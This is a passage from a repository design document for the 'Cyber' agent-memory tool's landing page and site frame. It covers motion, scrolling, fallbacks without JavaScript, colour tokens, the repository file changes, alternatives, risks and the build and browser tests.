**Its colours are the other scheme's tokens.** `bright` is the other scheme's canvas, near enough, so inside the band every token takes the other scheme's value: in dark mode the band is drawn with the light values (text `#0B0B0B`, focus ring `#0B0B0B`, `ok` `#2E7D1F`, hover `raised` `#D8D8D8`), and in light mode with the dark ones. Every pair is one app-console.md already checks.

### Motion

The tone is app-console.md's: crisp. The page's durations: 80 ms press, 56 ms release (70%), 200 ms crossfade, 360 ms fade-up, 620 ms for the hero's rise and 600 ms for the wordmark's letters. Things that follow the pointer or the reader (the nav's fill and bar, the tabs' underline, the comparison's dots) move on springs without overshoot you can see: stiffness 520 and damping 40 to 42, and 600 and 22 for the dots.

*   **On load, once:** the command console's brackets draw in; 2.4 s later its second command starts typing.
*   **Running while on screen:** the command console's cycle. It stops when they leave the screen or the page is hidden, and whenever the console's button reads Play (after Pause, or after focus in the console's tabs or panels).
*   **On scroll, once each:**
    *   Below the hero, the agent sockets, the safety cards, Install's steps, the story's pictures, the app card and the table fade up 8 px as each enters. Parts of one grid come 50 ms apart, at most five apart, so the grid fills in order; the agent sockets fill from the top left a diagonal at a time (fifth pass). Headings, the FAQ and the closing band do not move.
    *   Each module's scene plays 80 ms after the module appears.
    *   Each station's marker lights as the station reaches the middle of the screen, and stays lit.
    *   (Third pass) Install's steps fade up in turn and their drawings light; the comparison's tiles rise in turn and their dots spring in; the footer's wordmark is uncovered left to right as the page's end comes up. A part on screen when the page opens, or every part on a page opened on a fragment, shows at once.
*   **Following the reader:** the line under each section link, which fills as its section is read (fourth pass). And the story's rail (fifth pass): a bright line runs down it to the reading line, 55% down the screen, and each station lights as the line reaches it. The script writes how far the rail has been read (0 to 1) as a `--sp` property on it, and the CSS scales the line by it.
*   **Under the pointer,** as app-console.md's buttons do:
    *   **A button:** the raised fill on hover; a press turns its edge to the text colour within 80 ms and releases in 56 ms. The primary button's hover fill turns muted.
    *   **Nav links:** in the middle, a `raised` fill that slides to the hovered link; elsewhere, an underline grows on hover.
    *   **Install's plugin tabs:** the chosen tab's underline slides to the new one, and the new panel fades up (200 ms). All three panels stay in the page, the others `hidden`, so print and find in page reach them.
    *   **Agent sockets, safety cards, Install's steps and the comparison's tiles** (fourth pass): one set of corner brackets per grid slides to the item under the mouse; in the comparison they rest on Cyber's tile.
    *   **The copy button:** turns to "COPIED" with a green dot for 2 s, and a polite live region says "Copied".

### Smooth scrolling

Fifth pass. The wheel and trackpad ease the page to where they send it instead of stepping it, with [Lenis](https://github.com/darkroomengineering/lenis) (MIT, pinned at 1.3.27) at a lerp of 0.09: a wheel turn of 600 px is a third of the way there in two frames and settles in about half a second. In-page links (the section links, Install, Back to top) glide to their section the same way, stop under the top bar (the page's `scroll-padding-top`), and put the section's fragment in the address bar. A link followed from the keyboard moves focus to its section, as a jump would.

*   **Touch** keeps the phone's own scrolling; Lenis only eases the wheel.
*   **Areas that scroll sideways** (the table, the console's panels and command lines, the tab rows) keep their own scroll: Lenis lets a gesture through to any area that can still scroll that way.
*   **Reduce Motion** keeps the browser's scrolling, and links jump. **Without JavaScript** links jump too, or glide where the browser's `scroll-behavior: smooth` does.

### The sixth pass

The founder's review of the fifth pass, and what changed. Sections above that this pass replaces keep their text as a record; where they disagree, this section wins.

*   **The top bar** is 64 px tall. The brand is the mark, "Cyber" and the version in a small mono box. The section links are Agents, Safety, Compare, Install and FAQ, in 14 px sans; GitHub carries its icon; the bar's one button, **Get Cyber ↓**, goes to Install.
*   **The hero** puts its heading across both columns: "Correct an agent once." over "Every agent remembers.", at up to 104 px. In the second line, "Every agent" turns once through Codex, Gemini CLI, Cursor and OpenCode, about a second each, and stops on "Every agent". It is a static "Every agent" before the script runs, under Reduce Motion, and to a screen reader. Above the heading, a link names the version and goes to Install. Under the lede: the install command, **Get Cyber ↓** and **Quick start →**, a line of the six agents that start with your rules, and, under both columns, four numbers from the code: 8 agents whose history it reads, 6 that start with your rules, 2 models (one drafts, one checks), 0 HTTP clients in its own code.
*   **The story is removed,** with its night console. What it walked through (a night pass, the review, keeping a rule, the start block) is the hero console's, and Safety's.
*   **Safety has six cards,** each with a scene: the guard refusing a command, the second model rejecting a draft (its words from `capture.txt`), a token redacted on ingest, `cyber revert`, `cyber accept` refused when an agent runs it, and everything listed in one place. The heading is "Safe to leave running."
*   **The comparison is a table** of Cyber, the agents' built-in memory files (CLAUDE.md, AGENTS.md), claude-mem and Basic Memory, in eight rows: checked against what happened, who writes it, shared between agents, undo one change, secrets kept out, leaves the machine by default, the model that writes it, and licence. Each cell is a word and one line of why. The other three columns are read from each project's README and docs on 12 December 2026, and the subtitle says so; where a README says nothing, the cell says "not described". Every row and every column reacts to hover: the row and the column under the mouse are raised, and the corner brackets follow the row. A line under the table names what was not measured.
*   **Install is a chooser:** Terminal, Claude Code, Codex, Cyber.app and More (OpenCode, the DeepSeek harness, cargo), as a list of tabs beside one panel of numbered steps, each with its command and a copy button. Cyber.app's panel has a **Download** button for the zip on the current release and its size. A fragment such as `#install-app` opens that tab. Without script, every panel shows. The app card of the fourth pass is now this tab.
*   **Motion:** the chosen tab's highlight slides between tabs (Motion's shared layout), the panels cross-fade, and the comparison's dots spring in once. The rule stays: motion only where it says something.
*   **The hero's grid answers the pointer.** Around the pointer its lines brighten in a 220 px circle (a second grid layer masked at the pointer, placed through the CSSOM). The cell under the pointer gets corner brackets, and the cells it passes light and fade over 0.9 s, drawn on a canvas behind the content. A click on empty space sends a ring of lit cells across the grid. Links, buttons, the console, the command box and the numbers are left alone.
*   **A bracket cursor** follows the pointer on a spring across the page, 22 px square; over a link, button or tab it grows to frame it, and over the hero or a grid with its own brackets it steps aside. The system pointer stays. Both are off for touch, for Reduce Motion, without script and in print.
*   **The numbers under the hero** sit in one closed box with even padding, so no line runs past its edges.
*   **The footer's** "How it works" link becomes "Safety", and "Cyber.app" goes to `#install-app`.

### One frame for every page

Added after the sixth pass, at the founder's request ("these need an update too", about the documentation, the packs and themes pages, a submit page, a way to star the project, and the footer). The documentation and the registry's pages (Packs, Themes, each pack) take the landing page's frame, so the site reads as one:

*   **The same top bar:** the mark and "Cyber"; Docs, Packs, Themes and Submit in the middle, the current one marked with the 1.5 px line; a **Star** link to the repository and **Get Cyber ↓**, which goes to the landing page's Install. No script: under 900 px the links take a second row that scrolls sideways.
*   **The same footer:** the tagline "Correct an agent once. Every agent remembers.", the note that Cyber's own code has no HTTP client, three columns (Product, Docs, Project) and a **Star on GitHub** link. The landing page's footer takes the same columns and tagline; Compare leaves it, since it is one scroll away, and Themes, Submit a pack and Changelog join it.
*   **The same colours and type.** The site theme (`registry/site/theme.css`, a theme like any shared one) takes the landing page's grey values, dark unless the system asks for light, and Geist. The faces come from `fonts/fonts.css`, which the documentation and, when the site is built with the landing page, the registry's pages link; their pages' CSP gains `font-src 'self'`. `registry.css` still loads nothing and reads only the contract's properties.
*   **Star, not a count.** The star link goes to the repository, where GitHub asks the reader to sign in and star. The page shows no star count: reading it would make every visitor's browser ask GitHub, a host the site never contacts.
*   **The contract grows, version 1 kept:** the new classes (`hp-acts`, `hp-star`, `hp-get`, `hp-gh` and the `hp-foot-*` set) are added to [the contract](../themes.md#class-names) with plain rules in the base stylesheet, so a web theme restyles them as it restyles the rest.

### The registry's pages and Submit

Added with the frame above. The packs and themes lists become cards, and each card says what the pack does: a row gains `hp-desc`, the pack's one-line description, between its title and its meta line (added to the contract, version 1 kept). A pack's page shows it once, under its name. The install line stops asking for `<path to index.json>`: it reads `cyber add <name> --registry ~/Downloads/index.json`, and a pack's page says to download `index.json` first and what Cyber checks before it copies anything.

**Submit** is a page of its own (`submit.html`, page name `registry-submit`), not a form: the site runs no script and has no server. It walks an author through the steps in [`registry/README.md`](../../registry/README.md) as five numbered steps, shows the entry file with placeholders, and links to GitHub's new-file page with that entry filled in, so the pull request starts from the right path. Every Submit link (the top bar, the footers, the documentation's frame) goes there.

### JavaScript, no JavaScript, Reduce Motion

*   **The HTML and CSS default is the final state.** (With the second pass, the console's three panels show one under the other.) Every station is lit, every part is visible, the plugin blocks show as three labelled blocks, and the tab list and copy buttons are `hidden`.
*   **`landing.js` loads in `<head>` with `defer`** (third pass; the second pass loaded it without, to set a `js` class before the first paint). Once the page is parsed, React hydrates the prerendered HTML ([The third pass](#the-third-pass)); the parts below are its components' effects. A part that throws falls back to its prerendered HTML, and `ready` comes off ([The third pass](#the-third-pass)).
*   **Two classes, two kinds of state.**
    *   Under `@media (scripting: enabled)` go only CSS animations that end in the final state by themselves (the brackets drawing in, the field lighting up, the hero's rise), and the command console's single cell. They apply from the first paint and need nothing from the script.
    *   A state the script must undo (a part hidden until it enters, an unlit station, a scene's first frame) is styled only under `.ready`, which the script adds to `<html>` once its setup has run. If the script fails before that, the page stays in its final state. The one exception is the command console's single cell: if `landing.js` fails to load where script is allowed, the console shows its first panel and no tabs.
    *   It unhides the copy buttons.
    *   It turns the plugin blocks into tabs following the ARIA tabs pattern: arrow keys, Home and End; Claude Code is chosen first.
    *   It shows the top bar's menu button under 900 px, and watches which section is on screen.
    *   It unlights only the stations below the middle of the screen.
    *   It hides only the parts below the first screen until they enter.
    *   It writes `--sp` on the story's rail as the page scrolls (fifth pass). It never writes it under Reduce Motion, and the line that reads it is drawn only under `.ready` and `prefers-reduced-motion: no-preference`, so without script, with Reduce Motion, or in print the rail is its plain line.
    *   It starts smooth scrolling ([Smooth scrolling](#smooth-scrolling)), except under Reduce Motion.
    *   It turns the command console's panels into tabs and starts the cycle.
    *   It sets each field tick's and scene part's delay as a custom property through the CSSOM (`style.setProperty`), which the CSP allows; the HTML carries no style attribute.
*   **What is shown at once:**
    *   What is in view when the page opens, or when it opens on a `#` link, is never hidden. A page opened on a fragment shows everything at once.
    *   Find in page reaches hidden parts, because they keep their size; scrolling to them reveals them.
    *   Print shows everything.
*   **When copying fails** (the clipboard is refused, or the page is a file on disk):
    *   the script selects the command's text;
    *   the live region says "Press ⌘C to copy" on a Mac, or "Press Ctrl+C to copy" elsewhere.
*   **With Reduce Motion,** nothing fades, moves, types or animates. Every state is shown in its final form at once. The tabs and the copy buttons still work; Pause is hidden.
*   **Layout shift.** The console's head is 40 px in both states, and where script is allowed, from the first paint, its panels already share one cell the height of the tallest, so setting up the tabs doesn't move the hero. Install's panels become tabs once, far below the first screen.

## The look, on a page

### Colour

*   **The values** are app-console.md's table: canvas, frame, well, raised, edge, edge strong, text, muted, faint, tick lit and unlit, bright and bright ink, ok, warn and bad, dark and light.
*   **They are written twice:** as CSS custom properties in `landing.css`, and as a new `console` group in `brand/tokens.json`. `docs/site/check-tokens.mjs` fails when the two differ, as it already does for the demo and the `dark` and `light` groups.
*   **Dark and light:** dark is the default, and the light values apply under `prefers-color-scheme: light`.
*   **Two surfaces on top of them:** `card` for cards, tiles, the table and the footer, and `scene` for the small drawings and console wells set into them. In dark they are `frame` and `well`; in light they are `well` (white) and `canvas`, so a card is never darker than the page and a drawing sits recessed in it.
*   **Colour appears only on state, as a dot beside a word:** `ok` green for "agrees", "kept", "reverted" and "copied"; `bad` red for "rejected", "same mistake" and a test that fails; `warn` amber only for the guard's warning, because the guard warns and never blocks.
*   **What else may carry colour:**
    *   the app icon, a picture (cyber-mark.md);
    *   the agents' marks, drawn in `currentColor`, which is the text colour, or muted for the two agents that only have their history read;
    *   station markers, which fill with `bright`, a grey.

### Type

*   **Geist** for sentences; **Geist Mono** for labels, commands and numbers. Both are served from `docs/site/fonts/` (SIL OFL) and preloaded.
*   **Numbers** use tabular figures.

### Shapes

*   **Square corners** on panels and buttons.
*   **The primary button** is a plain square, filled with `bright`. The first pass gave it the mark's 45° cut; app-console.md keeps that cut for the bottom tabs and the tab strip, not for buttons, and the blind check read it as the reference's.
*   **Corner brackets** (two strokes, 10 px long, 1.5 px thick, in the text colour) on the command console, the night console, Cyber's verdict tile, and whatever item of a grid is under the mouse.
*   **Edges:** hairlines in `edge`; controls outlined in `edge strong`.
*   **Selection:** a chosen tab gets the 1.5 px underline. Cyber's column in the table is marked by its `raised` fill alone (fourth pass: its leading bar went with the others). Hover is marked by corner brackets, never by a bar.
*   **No glass, blur or gradient fill.** The hero's faint 48 px grid fades out under a radial mask, as the map's vignette is in the app. The footer's wordmark is drawn with a repeating linear gradient clipped to the letters: hard stops, lines, not a fill.
*   **One shadow,** under the command console: app-console.md's floating-card shadow.
*   **The closing band** is the one surface filled with `bright`, as the primary button is.

### Links and focus

*   **Links inside sentences** (FAQ answers, the install note, the table's head) are underlined at rest in `edge strong`; hover turns the underline to the text colour.
*   **Navigation and button links** carry their own cues: an underline on hover, or the button frame.
*   **The focus ring** is app-console.md's: 1.5 px in the text colour, 2 px outside the control. It is drawn inside for tabs, whose strip clips.
*   **A skip link** to Install comes first.
*   **Structure:** one `h1`; an `h2` for each section; an `h3` for each station and module; landmarks for `header`, `main`, both `nav`s and `footer`.

### Contrast and width

*   **Contrast:** app-console.md's checked pairs: 4.5:1 for text on every surface, and 3:1 for meaningful edges and state dots.
*   **Width:** content up to 1200 px, with a 24 px gutter (16 px on a phone). Every two-column part (the hero, the story's stations, the questions and the footer) splits it into equal halves with a 48 px gap, so every right column starts at the same place; the hero's right column, the console, never goes under 560 px. Nothing scrolls sideways at 320 px except long commands and the table, inside their own boxes, which are tab stops.

## What changes in the repository

| Path | Change |
|---|---|
| `docs/site/landing.html`, `landing.css`, `landing.js` | Rewritten as above, and built by `npm run build` in `docs/site/landing/web` (third pass): `landing.html` is the prerendered app in `web/shell.html`, `landing.js` the app's bundle, `landing.css` its stylesheet. All three are committed. |
| `docs/site/landing/` | New: `render.py` (`--data` writes `web/src/gen.json` from the agents' marks, the Cyber mark and `docs/site/demo/data.js`; `--check` fails on a stale `gen.json`, a missing built file, an inline style, or a console line not in the capture), `capture.sh`, `capture.txt`, and `web/`, the React app (`package.json` and its lock file, `vite.config.ts`, `tsconfig.json`, `shell.html`, `scripts/prerender.mjs`, `src/`). `web/node_modules/` and `web/.ssr/` are ignored. The CSP is `default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self'; font-src 'self'`. The `csp-nonce` meta and the glass hashes go. The mark appears twice, in the top bar and the footer. |
| `docs/site/glass/` | Removed, with `glass.js` and `glass.css` from the build. |
| `docs/site/media/` | Removed: the cyber film, its stills, the grading script and its licence file. |
| `docs/site/build.sh` | Stops copying `glass/dist` and `media/`, copies `brand/cyber-app-icon.svg` as `cyber-app-icon.svg`, and runs `render.py --check`. Its header comment says so, and that the landing page's files are built in `landing/web` and committed. Its page checks are unchanged: they already allow a page's own scripts under `script-src 'self'`. |
| `brand/tokens.json` | Gains the `console` group (dark and light). |
| `docs/site/check-tokens.mjs` | Also compares `landing.css` with the `console` group. |
| `brand/icons/check.mjs` | Expects the mark 2 times in `landing.html`, where it expected 4. |
| `docs/site/check-agent-marks.py` | Also fails unless all eight known agents appear on the landing page. |
| `crates/cyber-registry/tests/registry.rs` | `the_landing_page_is_the_index_and_links_inside_the_site`: the new `<title>`, and the `<h1>` as `<h1 id="hero-h"><span class="l1">One brain,</span> <span class="l2">many agents.</span></h1>` (each line its own span, so each rises on its own). `no_page_runs_script_or_reaches_another_host`: the one script, `<script src="landing.js"></script>`, and no `glass.js`. The links it requires (`packs.html`, `docs/index.html`, `docs/install.html`, GitHub) and `aria-current="page"` are all kept. |
| `docs/designs/README.md` | Lists this design. |

The page names the current version in the top bar, the FAQ, the footer and the plugin install lines, from `Cargo.toml` by way of `gen.json` ([The third pass](#the-third-pass)). `scripts/bump-version.sh` drops `docs/site/landing.html` from its list; a bump leaves `gen.json` stale, and `build.sh` fails until the page is rebuilt.

## Alternatives

*   **Keep the page and rename it.** This is the cheapest change. But it keeps a cyber film on a product named Cyber, a glass look the app is dropping, and the inline-style hashes.
*   **The console's shapes and type on the site's current colours** (`brand/tokens.json`'s graphite and lime). It would keep one palette across the site. But lime is the colour app-console.md retires, and the page would look unlike the product. The demo and docs move to the console colours in their own pull requests.
*   **Screenshots of Cyber.app.** These are the strongest proof once the console look ships. Today they would show screens no release has. Revisit them when #258–#260 ship, and the night console can then become a real screenshot.
*   **Pin the story and step it with scroll.** The study's strongest motion: the section sticks and one stage swaps per station. A review found what it costs here: the night console is taller than a short window, so a pinned stage cuts it off; the stations not on stage must be hidden, so find-in-page and screen readers lose them or meet text nobody can see; and a resize across the threshold changes the page's height by three screens. The timeline that lights with scroll keeps most of the effect, and hides nothing.
*   **A static console with tabs and no cycle.** Calmer and simpler. But a first-time reader would see one command's output and might never open the others; the cycle shows all three, and stops for anyone who reaches for it.
*   **CSS scroll-driven animations** for the timeline and reveals. Less script, but not in every browser the site supports, and the fallback would be the script anyway.
*   **A recorded clip of the terminal** in place of the command console. It would match the real terminal pixel for pixel, but it brings back a media pipeline, can't be read by a screen reader or found in page, and goes stale with every change to the output.
*   **A film or 3D hero,** such as the chip turning. It adds weight and brings back a media pipeline, for a picture that says nothing about what the product does. The night console shows the product's actual output.
*   **Keep the hand-written script** (the second pass's `landing.js`, plain DOM code). It was smaller (about 20 KB against about 150 KB compressed) and needed no npm. The founder ruled it out: the page should be built with a real UI library. React with Motion gives shared-layout transitions, enter and exit animations and spring physics without hand-rolled state, and the prerender keeps the no-JavaScript page and the CSP as they were.
*   **A client-only React app** (an empty `#root` filled by the script). Simpler to build, but the page would be blank without JavaScript, find in page and the registry's checks would see nothing, and nothing would show until 150 KB had loaded and run.
*   **A framework that prerenders for us** (Astro, Next.js static export). Either would do the prerender, but each brings its own build and output layout to a site whose other pages come from the registry and mdBook. A 20-line prerender script over Vite's SSR build is enough here.
*   **Keep the Liquid Glass components and restyle them.** They are built for refraction and blur, which the console look forbids. Little would remain but the build.

## Risks

*   **app-console.md's values change before it merges.** Then this page follows in the same release. `check-tokens.mjs` makes the page and `brand/tokens.json` agree, but not the app's `tokens.rs`. That third copy is compared by hand when either changes, and the pull request says so.
*   **The icon and the download disagree.** The app card shows the icon that #257 adds to the app. The page is published only from a commit where #257 is merged and a release has been built from it. Until then, publishing it would show an icon the download lacks.
*   **Install lines name a release that doesn't exist yet.** The DeepSeek Harness and OpenCode lines pin `#v1.0.0`, so the page is published after the `v1.0.0` tag exists. `publish.sh` is run by hand by the maintainer.
*   **Claims go stale.** The FAQ, comparison and feature text are carried over, not rewritten. The pull request lists every factual sentence it changed beyond the name.
*   **Two runs, two sets of numbers.** The night console and the field come from `data.js`, the command console from `capture.txt`, two runs of the demo home. Each run varies a little (durations, the brief's size, which evidence a rule cites, the session count: 58 in `data.js`). The page shows no number from both sources in the same place; the counts it shows in both (4, 4, 2, 10) come from fixtures and match.
*   **Rerunning the capture** needs the 1.0 binary (`CYBER_BIN`, or `target/debug/cyber`) and nothing else: the demo home's model and reviewer are the repository's stub. Its temporary folder, `CAPTURE_DIR`, must be outside any git checkout, or the demo's project names come out as the checkout's; the script refuses one inside.
*   **Capture order.** `cyber revert` changes the demo home, so `capture.sh` runs it last; run earlier, the morning would say 3 notes fixed.
*   **The console drifts from the binary.** A change to `view`, `brief` or `incidents` output makes the console out of date. `capture.sh` is rerun by hand; `render.py --check` then fails on any console line no longer printed.
*   **The output still says cyber in places.** The morning's headline, the brief's first line and the undo hints print "cyber" at 1.0. The console leaves those lines out rather than rewrite them. Whether they should say Cyber in 1.0 is a question for rename.md, raised separately.
*   **The built files drift from the source.** `landing.js`, `landing.css` and `landing.html` are committed and minified, so a diff of them can't be reviewed. The build stamp makes `build.sh` fail when the source changed without a rebuild, or a built file changed by hand; it can't show that the bundle is what the source builds to. That needs a rebuild and a diff (`npm ci && npm run build`, then `git diff --exit-code -- docs/site/landing.html docs/site/landing.js docs/site/landing.css`), which the pull request runs, and a CI job that does it is a change of its own (it needs npm in CI).
*   **The bundle is larger.** About 450 KB minified, 148 KB compressed: React and Motion, against about 20 KB for the second pass's script. It loads deferred from the site itself, so the prerendered page paints and reads before it arrives; the parts come alive when it has run. Motion's lazy loading could cut it later.
*   **Dependencies.** Nine npm packages and their tree, pinned in the lock file. Four (`react`, `react-dom`, `motion`, `lenis`) ship to every reader inside `landing.js`; the rest only build. None is loaded from another host.
*   **Motion costs attention and battery.** Two things run on their own (the console's cycle and the scan line), only on screen, and both stop with Pause; everything else runs once.
*   **A version bump re-badges the page.** The rebuild after a bump shows the new version, though the page's claims were checked only at 1.0.0. Nothing in `scripts/release.sh` asks for the page to be reread; until something does, the person cutting a release rereads the FAQ and the table.

## Testing

*   **The page's build:** `npm ci && npm run build` in `docs/site/landing/web`: the data, a type check (`tsc --noEmit`), the client and server builds, the prerender (which fails on an inline style), and `render.py --check`. Then `git diff --exit-code -- docs/site/landing.html docs/site/landing.js docs/site/landing.css`: the committed files are what the source builds to.
*   **The console's text:** `python3 -I docs/site/landing/render.py --check`, which `build.sh` runs: `gen.json` is fresh, the build stamp matches, the built files are there, and every console and scene line is in `capture.txt`.
*   **The site build:** `docs/site/build.sh` and its page checks, which cover the CSP, remote loads, every image's alt text and size, and every local link resolving.
*   **The registry:** `cargo test -p cyber-registry --locked`.
*   **The site checks:**
    *   `python3 -I docs/site/check-agent-marks.py .`
    *   `node docs/site/check-demo-render.mjs .`
    *   `node docs/site/check-tokens.mjs .`
    *   `node brand/icons/draw.mjs && git diff --exit-code -- brand/`
    *   `node brand/icons/check.mjs .`
*   **A scripted browser pass,** in Playwright WebKit (the copy pinned in `brand/icons/`), run locally:
    *   **Sizes:** 1440 × 900, 1024 × 768, 390 × 844 and 320 × 640, each in dark and light. The page must have no horizontal scroll, and Goal 1's items must be above the fold.
    *   **With JavaScript off:** no element is transparent or hidden except both tab lists, Pause, the copy buttons, the menu button, and (third pass) under 1100 px the section links, and under 900 px Packs and GitHub.
    *   **With Reduce Motion:** no transition or animation runs, and the console shows a whole panel.
    *   **The console:** it types and cycles; Pause stops it and the scan line, and Play starts them; focus in it or a tab press stops the cycle and the button reads Play; leaving the screen pauses it; the text in the DOM is whole at every moment of the typing.
    *   **Layout shift:** the hero's height and the top of the section after it are the same before and after the script's setup, at 1440 × 900 and 390 × 844.
    *   **The story:** stations light as they reach the middle.
    *   **Hover** (fourth pass): the brackets reach the hovered item of each grid, rest on Cyber's tile in the comparison, and never appear after a touch.
    *   **The top bar** (fourth pass): each link's line is empty before its section, partly filled in it, and full after it.
    *   **The closing band:** the contrast of its text (4.5:1) and focus ring (3:1) against `bright` is computed, in dark and light.
    *   **A script failure** (the script blocked after its first line): the page shows its final state.
    *   **Hydration** (third pass): no console error or warning, and no `securitypolicyviolation` event, on load or after using the page; `html.ready` is set, and neither `data-hydration` nor `data-failed` is.
    *   **A part that throws** (third pass; `IntersectionObserver` made to throw before the page loads): the parts fall back to their prerendered HTML, `ready` comes off, every heading is there, and nothing is faded.
    *   **Opened on `#compare`** (third pass): the comparison's tiles are shown at once.
    *   **Install's plugin panels** (third pass): all three stay in the page, two `hidden`; find in page reaches `cargo install`.
    *   **The top bar** (third pass): at 1100 px and under the menu button shows (1024 too); it opens, takes focus, closes on Escape and returns focus to its button; above 1100 px the section links mark the section on screen. Without JavaScript, no menu button shows, and at 390 px Docs is in the bar.
    *   **The keyboard:** every control is reachable; the tabs move with the arrow keys; focus is visible.

    It isn't added to CI. The site job has no browser, and adding one is a change of its own.
*   **The copy:** `unslop-ui`, the project's check for stock phrases in interface copy.
